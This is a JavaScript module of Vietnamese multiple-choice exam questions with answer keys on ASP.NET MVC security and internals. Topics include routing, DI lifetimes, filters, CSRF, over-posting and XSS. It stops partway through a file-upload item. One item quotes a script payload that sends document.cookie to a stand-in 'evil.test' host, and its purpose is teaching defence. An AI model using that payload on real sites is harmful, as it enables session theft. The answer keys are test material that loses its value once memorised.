// Chuyên đề NET6: Lập trình Web ASP.NET MVC & ASP.NET Core MVC Chuyên sâu (64 câu: 17 Hard, 24 Medium, 23 Easy)
module.exports = [
  // ==================== HARD (17 câu) ====================
  {
    difficulty: 'hard',
    difficultyRating: 1690,
    questionText: [
      'Cho hai Action trong `StudentController` của ứng dụng ASP.NET MVC (minh họa mẫu thiết kế **PRG — Post/Redirect/Get**):',
      '```csharp',
      '[HttpPost]',
      '[ValidateAntiForgeryToken]',
      'public IActionResult Create(StudentViewModel vm) {',
      '    if (!ModelState.IsValid) return View(vm);',
      '    _service.Create(vm);',
      '    ViewBag.SuccessMsg = "Thêm sinh viên thành công!";',
      '    TempData["ToastMsg"] = "Đã lưu hồ sơ vào CSDL!";',
      '    return RedirectToAction("Index");',
      '}',
      '```',
      'Khi trình duyệt thực hiện chuyển hướng sang `GET /Student/Index` và render tệp `Index.cshtml`, giá trị của `ViewBag.SuccessMsg` và `TempData["ToastMsg"]` trên trang `Index` lần lượt là gì?'
    ].join('\n'),
    options: [
      '`ViewBag.SuccessMsg` bị mất về **`null`** sau Redirect HTTP 302, còn `TempData["ToastMsg"]` giữ nguyên chuỗi **`"Đã lưu hồ sơ vào CSDL!"`** sang trang `Index`.',
      'Cả `ViewBag.SuccessMsg` và `TempData["ToastMsg"]` đều giữ nguyên đầy đủ giá trị chuỗi văn bản trên trang `Index.cshtml` và tồn tại vĩnh viễn qua 10 lần tải lại trang F5.',
      '`ViewBag.SuccessMsg` giữ nguyên chuỗi thông báo trên trang `Index`, còn `TempData["ToastMsg"]` bị xóa sạch về `null` ngay tại thời điểm gọi `RedirectToAction`.',
      'Chương trình ném ngoại lệ `InvalidOperationException` vì không được phép dùng `TempData` bên trong một phương thức đánh dấu `[HttpPost]`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc sống còn phân biệt **`ViewData` / `ViewBag` vs `TempData`** (Câu hỏi chắc chắn xuất hiện trong mọi đề thi ASP.NET MVC!):',
      '- **`RedirectToAction("Index")`** trả về mã **HTTP 302 Found** yêu cầu trình duyệt của người dùng **tạo một HTTP Request `GET /Student/Index` MỚI HOÀN TOÀN**!',
      '- **`ViewData` và `ViewBag`**: chỉ tồn tại trong phạm vi **1 HTTP Request duy nhất** (khi trả thẳng `return View(...)`). Hễ gặp `RedirectToAction`, request cũ kết thúc nên `ViewBag` và `ViewData` **mất sạch 100% (`null`)**!',
      '- **`TempData`** (lưu tạm qua Cookie hoặc Session): được thiết kế chuyên biệt để **sống sót qua 1 lần Redirect** sang request kế tiếp, và tự động bị xóa ngay cuối request mà nó được đọc lần đầu!',
      '✅ Giải thích đáp án đúng: Ở trang `Index`, `ViewBag.SuccessMsg` là `null`, còn `TempData["ToastMsg"]` đọc được thông báo thành công.',
      '⚠️ Mở rộng cực hay hỏi thi: Nếu đã đọc `TempData["ToastMsg"]` một lần mà vẫn muốn giữ nó sống tiếp cho request sau nữa, bạn gọi **`TempData.Keep("ToastMsg")`** hoặc đọc mà không đánh dấu xóa bằng **`TempData.Peek("ToastMsg")`**!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1680,
    questionText: [
      'Trong tệp `Program.cs` của ứng dụng ASP.NET Core MVC có tích hợp đăng nhập xác thực và phân quyền (`[Authorize]`), thứ tự đăng ký các **Middleware** vào HTTP Request Pipeline nào dưới đây là ĐÚNG chuẩn để không bị lỗi 401/403 sai hoặc lỗi không nhận file CSS/JS tĩnh?',
      '1) `app.UseStaticFiles();`',
      '2) `app.UseRouting();`',
      '3) `app.UseAuthentication();`',
      '4) `app.UseAuthorization();`',
      '5) `app.MapControllerRoute(...);`'
    ].join('\n'),
    options: [
      'Thứ tự chuẩn là `(1) UseStaticFiles` → `(2) UseRouting` → `(3) UseAuthentication` → `(4) UseAuthorization` → `(5) MapControllerRoute`.',
      'Đặt `(4) UseAuthorization` đứng trước `(3) UseAuthentication` để kiểm tra quyền hạn trước khi biết người dùng đang đăng nhập là ai.',
      'Đặt `(5) MapControllerRoute` lên đầu tiên trước cả `(2) UseRouting` và `(3) UseAuthentication`.',
      'Thứ tự các lệnh `app.Use...` trong `Program.cs` hoàn toàn không ảnh hưởng gì tới kết quả chạy vì ASP.NET Core tự động sắp xếp lại theo thứ tự bảng chữ cái.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cốt lõi của **ASP.NET Core Middleware Pipeline**: Các Middleware xếp nối tiếp nhau thành đường ống hai chiều — **thứ tự gọi `app.Use...` trong `Program.cs` quyết định trực tiếp thứ tự chạy của mọi HTTP Request**!',
      '✅ Giải thích tại sao thứ tự `(1) → (2) → (3) → (4) → (5)` là bất di bất dịch:',
      '1. `UseStaticFiles()`: trả nhanh ngay các file ảnh/CSS/JS trong `wwwroot` ở đầu ống mà không tốn công đi qua kiểm tra routing/auth.',
      '2. `UseRouting()`: phân tích URL để biết request này khớp với Controller/Action nào và gắn metadata `[Authorize]` nào.',
      '3. **`UseAuthentication()` (Xác thực — Bạn là ai?)**: giải mã Cookie/JWT để dựng danh tính `HttpContext.User` — **BẮT BUỘC đứng trước `UseAuthorization()`**!',
      '4. **`UseAuthorization()` (Phân quyền — Bạn được phép làm gì?)**: kiểm tra `HttpContext.User` vừa dựng ở bước 3 có thỏa `[Authorize(Roles = "Admin")]` hay không.',
      '5. `MapControllerRoute(...)`: thực thi Action của Controller nếu đã vượt qua chốt phân quyền.',
      '⚠️ Bẫy kinh điển gây mất hàng giờ debug: Viết đảo `UseAuthorization()` lên trước `UseAuthentication()` — khi đó lúc kiểm tra quyền thì `User` vẫn chưa được đọc từ Cookie nên dù đã đăng nhập đúng vẫn bị đá ra trang Login liên tục!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1670,
    questionText: 'Trong hệ thống Dependency Injection (DI) của ASP.NET Core MVC, một lập trình viên đăng ký `builder.Services.AddDbContext<AppDbContext>(...)` (vòng đời mặc định là **`Scoped`**) và đăng ký một dịch vụ `builder.Services.AddSingleton<ReportCacheService>()`, nhưng bên trong Constructor của `ReportCacheService` lại tiêm trực tiếp `AppDbContext` vào! Chuyện gì sẽ xảy ra khi khởi chạy ứng dụng?',
    options: [
      'Gây lỗi kiến trúc **Captive Dependency** (`Singleton` giam giữ `Scoped DbContext`), khiến bộ kiểm tra `ValidateScopes` ném ngoại lệ **`InvalidOperationException`**.',
      'Ứng dụng chạy hoàn toàn ổn định và hiệu năng tăng gấp 10 lần vì mọi người dùng đều dùng chung an toàn một đối tượng `AppDbContext` duy nhất.',
      'ASP.NET Core tự động giáng cấp `ReportCacheService` xuống thành `Transient` mà không phát bất kỳ thông báo hay ngoại lệ nào.',
      'Trình biên dịch C# báo lỗi cú pháp ngay lúc nhấn nút Build vì lớp `AppDbContext` không được phép đặt làm tham số của Constructor.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc vàng của **3 Vòng đời DI (`Singleton` > `Scoped` > `Transient`)** trong ASP.NET Core:',
      '- Một dịch vụ có vòng đời ngắn hơn **được phép** nhận inject dịch vụ có vòng đời bằng hoặc dài hơn nó (ví dụ `Scoped` Controller nhận `Scoped DbContext` và `Singleton IConfiguration` là hoàn toàn hợp lệ).',
      '- Ngược lại, một dịch vụ **`Singleton` (sống suốt đời app) TUYỆT ĐỐI KHÔNG ĐƯỢC inject trực tiếp dịch vụ `Scoped` (sống theo từng HTTP Request)**! Nếu làm vậy, `DbContext` bị giam giữ vĩnh viễn trong `Singleton` (**Captive Dependency**).',
      '✅ Giải thích đáp án đúng: ASP.NET Core bật sẵn `ValidateScopes` và `ValidateOnBuild` ở môi trường Development để chặn ngay bằng `InvalidOperationException`. Khi một `Singleton` (hoặc `BackgroundService`) thực sự cần dùng `DbContext`, cách chuẩn mực là inject **`IServiceScopeFactory`**, sau đó mỗi lần chạy tạo scope ngắn hạn: `using var scope = _scopeFactory.CreateScope(); var db = scope.ServiceProvider.GetRequiredService<AppDbContext>();`!',
      '⚠️ Đây là câu hỏi phân loại mức Khó rất đặc trưng kiểm tra sự hiểu biết kết hợp cả **MVC Dependency Injection** lẫn **EF Code First `DbContext`**!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1660,
    questionText: [
      'Cho bảng cấu hình Định tuyến theo quy ước (Conventional Routing) trong một ứng dụng ASP.NET Core MVC:',
      '```csharp',
      'app.MapControllerRoute(',
      '    name: "default",',
      '    pattern: "{controller=Home}/{action=Index}/{id?}");',
      '',
      'app.MapControllerRoute(',
      '    name: "blog",',
      '    pattern: "tin-tuc/{year:int}/{slug}",',
      '    defaults: new { controller = "Article", action = "Detail" });',
      '```',
      'Khi người dùng truy cập URL `/tin-tuc/2026/hoc-dotnet`, điều gì sẽ xảy ra với thứ tự khai báo hai route như trên?'
    ].join('\n'),
    options: [
      'Bị lỗi **HTTP 404 Not Found** do route tổng quát `default` đứng trên đã chặn khớp trước (`controller="tin-tuc"`); phải đặt route cụ thể `blog` lên trước `default`.',
      'Hệ thống luôn gọi đúng `ArticleController.Detail(2026, "hoc-dotnet")` vì bộ định tuyến luôn ưu tiên route khai báo ở dưới cùng.',
      'Hệ thống tự động gọi `HomeController.Index()` và truyền toàn bộ chuỗi `"/tin-tuc/2026/hoc-dotnet"` vào tham số `id`.',
      'Ứng dụng không biên dịch được vì ASP.NET Core MVC chỉ cho phép gọi `MapControllerRoute` tối đa 1 lần duy nhất trong tệp `Program.cs`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc sống còn của **Conventional Routing Order**: Bộ định tuyến đánh giá các mẫu URL theo **thứ tự từ TRÊN xuống DƯỚI** và chọn ngay **route đầu tiên khớp cấu trúc phân đoạn (segments)** (mà không quay lui tìm Controller thật nếu phân đoạn đã khớp mẫu!).',
      '✅ Giải thích từng bước bẫy định tuyến:',
      '- URL `/tin-tuc/2026/hoc-dotnet` có đúng 3 phân đoạn `seg1/seg2/seg3`.',
      '- Gặp route `default` `"{controller=Home}/{action=Index}/{id?}"` ở dòng đầu tiên: 3 phân đoạn khớp hoàn hảo với `{controller} = "tin-tuc"`, `{action} = "2026"`, `{id} = "hoc-dotnet"`!',
      '- Hệ thống đi tìm lớp `tin-tucController` không thấy → trả ngay **404 Not Found**, không bao giờ chạm xuống route `"blog"` phía dưới!',
      '⚠️ Quy tắc vàng cần nhớ: Trong Conventional Routing (`RouteConfig.cs` hoặc `MapControllerRoute`), luôn đặt **Route cụ thể / chuyên biệt ở TRÊN**, và đặt **Route mặc định tổng quát `{controller=Home}/{action=Index}/{id?}` ở CUỐI CÙNG** (hoặc dùng **Attribute Routing** `[Route("tin-tuc/{year:int}/{slug}")]` vốn luôn có độ ưu tiên khớp chính xác cao hơn Conventional Routing)!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1650,
    questionText: [
      'Một biểu mẫu chỉnh sửa hồ sơ cá nhân của sinh viên trên View chỉ hiển thị 2 ô nhập là `FullName` và `Phone`. Tuy nhiên, ở Action xử lý lưu dữ liệu, lập trình viên lại nhận trực tiếp thực thể Entity Framework `User` làm tham số:',
      '```csharp',
      '[HttpPost]',
      'public async Task<IActionResult> UpdateProfile(User user) {',
      '    _db.Users.Update(user);',
      '    await _db.SaveChangesAsync();',
      '    return RedirectToAction("Index");',
      '}',
      '```',
      'Đoạn mã trên chứa lỗ hổng bảo mật Web MVC kinh điển nào và cách phòng chống chuẩn nhất là gì?'
    ].join('\n'),
    options: [
      'Lỗ hổng **Over-Posting (Mass Assignment)** cho phép chèn lén `Role=Admin`; khắc phục bằng cách tách riêng **`UpdateProfileViewModel`** chỉ chứa `FullName` và `Phone`.',
      'Lỗ hổng **SQL Injection**: vì `_db.Users.Update(user)` trong Entity Framework nối chuỗi SQL trực tiếp không dùng tham số.',
      'Đoạn mã trên an toàn tuyệt đối 100% vì Model Binder của ASP.NET MVC tự động đọc tệp `.cshtml` để bỏ qua mọi trường dữ liệu không có thẻ `<input>` trên giao diện.',
      'Lỗi biên dịch C# vì phương thức `[HttpPost]` không bao giờ được phép trả về kiểu bất đồng bộ `Task<IActionResult>`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức bảo mật trọng tâm của ASP.NET MVC (**Over-Posting / Mass Assignment Vulnerability**):',
      '- **Model Binder** hoàn toàn KHÔNG biết tệp `.cshtml` của bạn vẽ mấy ô `<input>` — nó cứ đối chiếu mọi cặp `key=value` gửi lên trong HTTP POST Form/JSON với TẤT CẢ các thuộc tính `public { get; set; }` của lớp tham số `User`!',
      '- Nếu lớp Entity `User` có thuộc tính `public string Role { get; set; }` hay `public bool IsApproved { get; set; }`, kẻ xấu chỉ cần gửi thêm `Role=Admin` trong payload POST là tự nâng quyền lên Admin ngay lập tức!',
      '✅ Giải thích đáp án đúng: Tạo **`ViewModel` / `InputDto`** chỉ khai báo đúng các trường cho phép sửa (`FullName`, `Phone`), nạp Entity thật từ DB (`FindAsync`) và ánh xạ đúng 2 trường đó sang!',
      '⚠️ Giải pháp phụ trợ của MVC: Có thể giới hạn danh sách thuộc tính cho phép bind bằng **`[Bind("FullName,Phone")]`** hoặc chặn riêng trường nhạy cảm bằng `[BindNever]`.'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1640,
    questionText: [
      'Cho Action Controller nhận dữ liệu từ nhiều nguồn khác nhau trong một HTTP Request tới địa chỉ `POST /Users/Edit/42?notify=true` kèm thân dữ liệu Form có chứa một trường trùng tên `id = 99`:',
      '```csharp',
      '[HttpPost]',
      'public IActionResult Edit(int id, string name, bool notify) { ... }',
      '```',
      'Khi bạn KHÔNG gắn các attribute chỉ định nguồn tường minh (`[FromRoute]`, `[FromForm]`, `[FromQuery]`), bộ **Default Model Binder** của ASP.NET Core MVC sẽ tra cứu các nguồn dữ liệu theo thứ tự ưu tiên mặc định nào và biến `id` sẽ nhận giá trị bao nhiêu?'
    ].join('\n'),
    options: [
      'Thứ tự ưu tiên mặc định là **`1. Form values` → `2. Route values` → `3. Query string`**, do đó biến `id` nhận giá trị **`99`** từ Form.',
      'Thứ tự ưu tiên mặc định là `Query string` → `Route values` → `Form values`, nên biến `id` luôn nhận giá trị `0`.',
      'Model Binder ném ngoại lệ `AmbiguousMatchException` mỗi khi một tên tham số xuất hiện ở cả Form lẫn Route URL.',
      'Model Binder chỉ đọc được dữ liệu từ `Query string` trên URL, hoàn toàn không tự đọc được các ô `<input name="name">` trong thân biểu mẫu POST.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cốt lõi của **ASP.NET Core Model Binding Value Providers Order** (Thứ tự ưu tiên từ cao xuống thấp):',
      '1. **`FormValueProvider` (`Request.Form`)**: dữ liệu các trường gửi từ `<form method="post">`.',
      '2. **`RouteValueProvider` (`RouteData.Values`)**: các tham số trích từ mẫu đường dẫn `{controller}/{action}/{id}`.',
      '3. **`QueryStringValueProvider` (`Request.Query`)**: các tham số sau dấu `?` trên URL (`?page=2&notify=true`).',
      '✅ Giải thích đáp án đúng: Vì `Form` đứng số 1 trước `Route`, nếu trong Form có `<input type="hidden" name="id" value="99" />` trong khi URL là `/Users/Edit/42`, thì `id` nhận **`99`**! Và nếu request gửi dạng **JSON body (`application/json`)** cho AJAX/Fetch API, Default Value Providers sẽ không đọc JSON trừ khi tham số có **`[FromBody]`** (hoặc Controller gắn `[ApiController]`)!',
      '⚠️ Các Attribute chỉ định nguồn chính xác cần thuộc: `[FromForm]`, `[FromRoute]`, `[FromQuery]`, `[FromBody]` (JSON), `[FromHeader]`, và `[FromServices]` (tiêm thẳng DI Service vào riêng 1 Action!).'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1630,
    questionText: [
      'Trong tệp bố cục dùng chung `Views/Shared/_Layout.cshtml` của ứng dụng ASP.NET MVC, lập trình viên viết dòng lệnh sau ở ngay trước thẻ đóng `</body>`:',
      '```html',
      '@RenderSection("Scripts")',
      '```',
      'Sau đó lập trình viên tạo trang `Views/Home/About.cshtml` sử dụng `_Layout.cshtml` này nhưng trang `About.cshtml` chỉ hiển thị văn bản tĩnh nên KHÔNG khai báo khối `@section Scripts { ... }`. Chuyện gì sẽ xảy ra khi người dùng truy cập `/Home/About`?'
    ].join('\n'),
    options: [
      'Ném ngoại lệ **`InvalidOperationException`** vì mặc định `RenderSection` có `required: true`; cần sửa thành **`@RenderSection("Scripts", required: false)`**.',
      'Trang `/Home/About` vẫn hiển thị bình thường không lỗi vì mặc định mọi lệnh `@RenderSection` trong Razor đều là không bắt buộc (`required: false`).',
      'Razor View Engine tự động bỏ qua `_Layout.cshtml` và chỉ trả về văn bản thô không có thanh điều hướng cho trang `About`.',
      'Ứng dụng không biên dịch được tệp `Program.cs` ngay từ lúc nhấn nút Build trong Visual Studio.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cốt lõi của **Razor Layout (`@RenderBody` vs `@RenderSection`)**:',
      '- **`@RenderBody()`**: xuất hiện **đúng 1 lần bắt buộc** trong `_Layout.cshtml`, là khe cắm chính nhúng toàn bộ phần nội dung tự do (không nằm trong `@section`) của View con.',
      '- **`@RenderSection("TenSection", required: bool)`**: nhúng các vùng nội dung phụ có đặt tên (như `@section Scripts` ở cuối body hay `@section Styles` trên `<head>`). Chữ ký mặc định của `@RenderSection("Scripts")` có **`required = true`**!',
      '✅ Giải thích đáp án đúng: Nếu quên truyền **`required: false`**, bất kỳ View con nào không viết `@section Scripts { ... }` đều làm sập trang với lỗi `InvalidOperationException: The layout page \'/Views/Shared/_Layout.cshtml\' cannot find the section \'Scripts\' in the content page`! Vì vậy trong mọi project mẫu của Microsoft luôn viết: **`@await RenderSectionAsync("Scripts", required: false)`**.',
      '⚠️ Một câu hỏi bẫy thực tế cực kỳ phổ biến trong các bài kiểm tra trắc nghiệm và vấn đáp đồ án ASP.NET MVC!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1620,
    questionText: 'Bên trong lớp `OrderController : Controller` của ASP.NET MVC, bạn cần viết một phương thức trợ giúp có phạm vi `public decimal CalculateShippingFee(string city)` để một lớp Unit Test bên ngoài gọi kiểm thử, nhưng bạn TUYỆT ĐỐI KHÔNG MUỐN người dùng trên trình duyệt có thể gõ URL `/Order/CalculateShippingFee?city=DaNang` để kích hoạt phương thức này như một Web Action. Bạn phải gắn thuộc tính nào lên phương thức đó?',
    options: [
      'Gắn thuộc tính **`[NonAction]`** ngay phía trên phương thức `public decimal CalculateShippingFee(...)`.',
      'Gắn thuộc tính `[AllowAnonymous]` ngay phía trên phương thức (thuộc tính này lại mở toang cho mọi người chưa đăng nhập đều gọi được qua URL!).',
      'Gắn thuộc tính `[ActionName("Hidden")]` ngay phía trên phương thức (người dùng chỉ cần gõ URL `/Order/Hidden` là vẫn gọi được!).',
      'Gắn thuộc tính `[NotMapped]` ngay phía trên phương thức (đây là thuộc tính của Entity Framework, không ngăn được MVC Routing!).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cốt lõi về **Public Methods trong MVC Controller**:',
      '- Mặc định trong ASP.NET MVC, **TẤT CẢ các phương thức `public` không tĩnh (non-static)** khai báo bên trong lớp kế thừa `Controller` đều tự động được phơi ra làm **Action Method** có thể triệu gọi từ trình duyệt qua URL `/{Controller}/{MethodName}`!',
      '- Nếu phương thức chỉ dùng nội bộ trong Controller thì giải pháp đơn giản nhất là đổi nó sang **`private`**. Nhưng nếu vì lý do kế thừa/kiểm thử mà phương thức phải giữ là **`public`**, bạn bắt buộc gắn Action Selector **`[NonAction]`** để báo cho bộ định tuyến MVC loại trừ nó hoàn toàn khỏi bảng Action!',
      '✅ Giải thích đáp án đúng: **`[NonAction]`** biến một phương thức `public` trong Controller thành hàm C# bình thường (truy cập qua URL sẽ trả về **404 Not Found**).',
      '⚠️ Phân biệt 3 Action Selectors của MVC: **`[ActionName("...")]`** (đổi tên bí danh Action trên URL), **`[NonAction]`** (không phải Action), và **Action Verbs** (`[HttpGet]`, `[HttpPost]`, `[HttpPut]`, `[HttpDelete]`).'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1610,
    questionText: 'Hệ thống Bộ lọc (Filter Pipeline) trong ASP.NET Core MVC cho phép chèn logic cắt ngang (cross-cutting concerns) bọc quanh quá trình thực thi Action. Thứ tự thực thi chuẩn từ ngoài vào trong của 5 loại Filter trong ASP.NET Core MVC là thứ tự nào?',
    options: [
      '`1. Authorization Filters` → `2. Resource Filters` → *(Model Binding)* → `3. Action Filters` → `4. Exception Filters` → `5. Result Filters`.',
      '`Result Filters` chạy đầu tiên để vẽ giao diện HTML xong rồi mới chạy `Authorization Filters` để kiểm tra xem người dùng có quyền xem trang đó hay không.',
      '`Action Filters` chạy trước cả `Authorization Filters`, nên người dùng chưa đăng nhập vẫn kích hoạt được toàn bộ logic bên trong `OnActionExecuting`.',
      'ASP.NET Core MVC chỉ có duy nhất 1 loại Filter là `Exception Filter` và nó luôn chạy trước khi Model Binding bắt đầu.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**5 Tầng Filter Pipeline trong ASP.NET Core MVC** — chạy bên trong Middleware Định tuyến):',
      '1. **Authorization Filters (`[Authorize]`)**: chạy **ĐẦU TIÊN** — nếu không có quyền thì ngắt mạch trả ngay `401/403` mà không tốn CPU chạy Model Binding hay Action!',
      '2. **Resource Filters (`IResourceFilter`)**: chạy trước cả Model Binding (rất hợp để trả Response Cache tức thì hoặc kiểm tra kích thước upload lớn).',
      '   *(→ Bước **Model Binding & Validation** diễn ra ngay giữa Resource Filter và Action Filter!)*',
      '3. **Action Filters (`IActionFilter` / `ActionFilterAttribute`)**: `OnActionExecuting` chạy ngay trước khi vào Action (lúc này `ModelState` đã có sẵn để kiểm tra!), và `OnActionExecuted` chạy ngay sau khi Action trả về.',
      '4. **Exception Filters (`IExceptionFilter`)**: bắt các ngoại lệ không được `try-catch` phát sinh trong quá trình tạo Controller, Model Binding, hoặc chạy Action.',
      '5. **Result Filters (`IResultFilter`)**: bọc trước và sau bước thực thi `IActionResult` (render Razor View hoặc tuần tự hóa JSON).',
      '✅ Giải thích đáp án đúng: Trình tự chuẩn là **`Authorization → Resource → [Model Binding] → Action → Exception → Result`**.',
      '⚠️ Lưu ý bẫy thi: Nhờ Model Binding nằm trước `Action Filter`, trong `OnActionExecuting` bạn kiểm tra được `context.ModelState.IsValid`, còn trong `AuthorizationFilter` hoặc `ResourceFilter` thì Model chưa được bind!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1600,
    questionText: 'Để bảo vệ các biểu mẫu thay đổi dữ liệu (`POST` chuyển tiền, đổi mật khẩu, xóa bản ghi) trong ứng dụng ASP.NET MVC chống lại cuộc tấn công giả mạo yêu cầu liên trang **CSRF / XSRF (Cross-Site Request Forgery — nơi trang web độc hại lợi dụng Cookie đăng nhập sẵn trên trình duyệt nạn nhân để lén gửi POST form)**, cơ chế phòng vệ đôi nào bắt buộc phải đi kèm nhau?',
    options: [
      'Ở View nhúng Anti-Forgery Token ẩn trong `<form>` (qua Form Tag Helper hoặc **`@Html.AntiForgeryToken()`**), và ở Action gắn **`[ValidateAntiForgeryToken]`**.',
      'Chỉ cần đổi phương thức biểu mẫu từ `method="post"` sang `method="get"` là chống được hoàn toàn tấn công CSRF.',
      'Chỉ cần dùng cú pháp `@Model.Content` để mã hóa HTML trên View là tự động chặn được mọi biểu mẫu POST giả mạo gửi lên Controller.',
      'Đặt thuộc tính `[AllowAnonymous]` lên Action `TransferMoney` để máy chủ không cần đọc Cookie phiên đăng nhập nữa.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức bảo mật Web MVC cốt lõi (**Synchronizer Token / Double-Submit Cookie Pattern chống CSRF**):',
      '- Trình duyệt tự động đính kèm Cookie đăng nhập của người dùng mỗi khi bất kỳ trang web xấu nào gửi `<form action="https://bank.com/Transfer" method="post">`.',
      '- Khi dùng **`@Html.AntiForgeryToken()`** (hoặc `<form asp-controller="..." asp-action="..." method="post">` trong ASP.NET Core tự động chèn sẵn!), MVC phát hành **2 mảnh ghép khớp nhau**: (1) một Anti-Forgery Cookie `HttpOnly` và (2) một thẻ `<input name="__RequestVerificationToken" type="hidden" value="..." />` nằm ngay trong HTML của form thật (trang web độc hại ở domain khác bị chính sách Same-Origin chặn nên không thể đọc được token ẩn này!).',
      '- Ở phía Server, **`[ValidateAntiForgeryToken]`** đối chiếu token trong Form với token trong Cookie; nếu thiếu hoặc lệch sẽ chặn đứng ngay bằng mã **HTTP 400 Bad Request**!',
      '✅ Giải thích đáp án đúng: Luôn nhớ cặp đôi bất khả phân ly: **`@Html.AntiForgeryToken()` / Form Tag Helper** trên View + **`[ValidateAntiForgeryToken]`** trên Action `[HttpPost]`!',
      '⚠️ Phân biệt rõ 3 lỗ hổng bảo mật Web trong đề thi: **SQL Injection** → chống bằng Parameterized Queries / EF LINQ; **XSS (Cross-Site Scripting)** → chống bằng Razor HTML Encoding `@`; **CSRF** → chống bằng `AntiForgeryToken`!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1590,
    questionText: [
      'Trong Razor View `.cshtml`, một lập trình viên cần hiển thị nội dung bình luận `Model.CommentText` do người dùng khác nhập vào. So sánh hai cách viết sau:',
      '- Cách A: `<p>@Model.CommentText</p>`',
      '- Cách B: `<p>@Html.Raw(Model.CommentText)</p>`',
      'Nếu một kẻ tấn công đã nhập nội dung bình luận là `<script>fetch(\'https://evil.test/?c=\'+document.cookie)</script>`, sự khác biệt về bảo mật giữa Cách A và Cách B là gì?'
    ].join('\n'),
    options: [
      'Cách A (`@Model.CommentText`) tự mã hóa HTML chống **XSS**, còn Cách B (`@Html.Raw(...)`) xuất thẳng thẻ `<script>` thô làm chạy mã độc đánh cắp Cookie (**Stored XSS**).',
      'Cách B (`@Html.Raw(...)`) an toàn hơn vì hàm `Raw` tự động quét và xóa bỏ mọi thẻ `<script>` nguy hiểm trước khi gửi xuống trình duyệt.',
      'Cả Cách A và Cách B đều làm trình duyệt thực thi đoạn mã JavaScript độc hại giống hệt nhau vì Razor không có cơ chế mã hóa HTML tự động.',
      'Cách A bị lỗi biên dịch nếu chuỗi `CommentText` có chứa dấu nhỏ hơn `<` hoặc dấu lớn hơn `>`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**Cơ chế chống XSS mặc định của Razor View Engine**):',
      '- Mọi biểu thức xuất bằng ký tự **`@`** trong Razor (`@Model.CommentText`, `@ViewBag.Name`) mặc định đều tự động đi qua bộ **HTML Encoder** (`<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`, `"` → `&quot;`), biến mọi đoạn script chèn lén thành văn bản hiển thị vô hại trên màn hình!',
      '- Ngược lại, **`@Html.Raw(...)`** tắt hoàn toàn HTML Encoding và in nguyên văn chuỗi HTML thô ra trang — nếu truyền dữ liệu người dùng chưa qua bộ lọc khử độc (HTML Sanitizer) vào `@Html.Raw(...)`, ứng dụng dính ngay lỗ hổng **Stored / Reflected XSS (Cross-Site Scripting)**!',
      '✅ Giải thích đáp án đúng: Luôn dùng `@Model.Prop` mặc định cho dữ liệu người dùng; chỉ dùng `@Html.Raw` cho nội dung quản trị tin cậy tuyệt đối hoặc đã lọc trắng thẻ an toàn bằng thư viện chuyên dụng (như `HtmlSanitizer`).',
      '⚠️ Lưu ý thêm: Ngay cả với Cookie phiên đăng nhập, cũng nên luôn bật cờ **`HttpOnly = true`** để `document.cookie` trên JavaScript không thể đọc được token phiên!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1580,
    questionText: [
      'Xét tính năng tải tập tin ảnh đại diện (File Upload) trong một biểu mẫu ASP.NET Core MVC gửi tới Action `public async Task<IActionResult> UploadAvatar(IFormFile avatarFile)`. Để tham số `avatarFile` nhận được tập tin mà KHÔNG bị `null`, thẻ `<form>` trên Razor View BẮT BUỘC phải khai báo thuộc tính nào đúng?'
    ].join('\n'),
    options: [
      'Thẻ `<form>` bắt buộc có **`method="post"`** và **`enctype="multipart/form-data"`**, kèm `<input type="file" name="avatarFile" />` khớp tên tham số.',
      'Thẻ `<form>` chỉ cần để mặc định `enctype="application/x-www-form-urlencoded"` và đặt `method="get"` là tải được tập tin ảnh nhị phân dung lượng 10 MB.',
      'Thẻ `<form>` phải đặt `enctype="text/plain"` và bên phía Controller bắt buộc phải dùng kiểu `string avatarFile` để hứng toàn bộ bức ảnh.',
      'ASP.NET Core MVC không cho phép tải tập tin qua thẻ `<form>` HTML mà bắt buộc người dùng phải chép tệp qua giao thức FTP.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc kinh điển (Lỗi số 1 khiến sinh viên làm đồ án MVC tải ảnh lên cứ thấy `IFormFile == null`!):',
      '- Mặc định một thẻ `<form method="post">` HTML dùng kiểu mã hóa `application/x-www-form-urlencoded`, vốn **chỉ gửi tên chuỗi văn bản** chứ KHÔNG gửi luồng byte nhị phân của tệp tin!',
      '- Muốn trình duyệt đóng gói luồng nhị phân của tệp gửi lên để Model Binder ánh xạ vào **`IFormFile`** (hoặc `HttpPostedFileBase` trên MVC 5 cũ, hay `List<IFormFile>` cho nhiều tệp), thẻ `<form>` **BẮT BUỘC phải có `method="post"` VÀ `enctype="multipart/form-data"`**!',
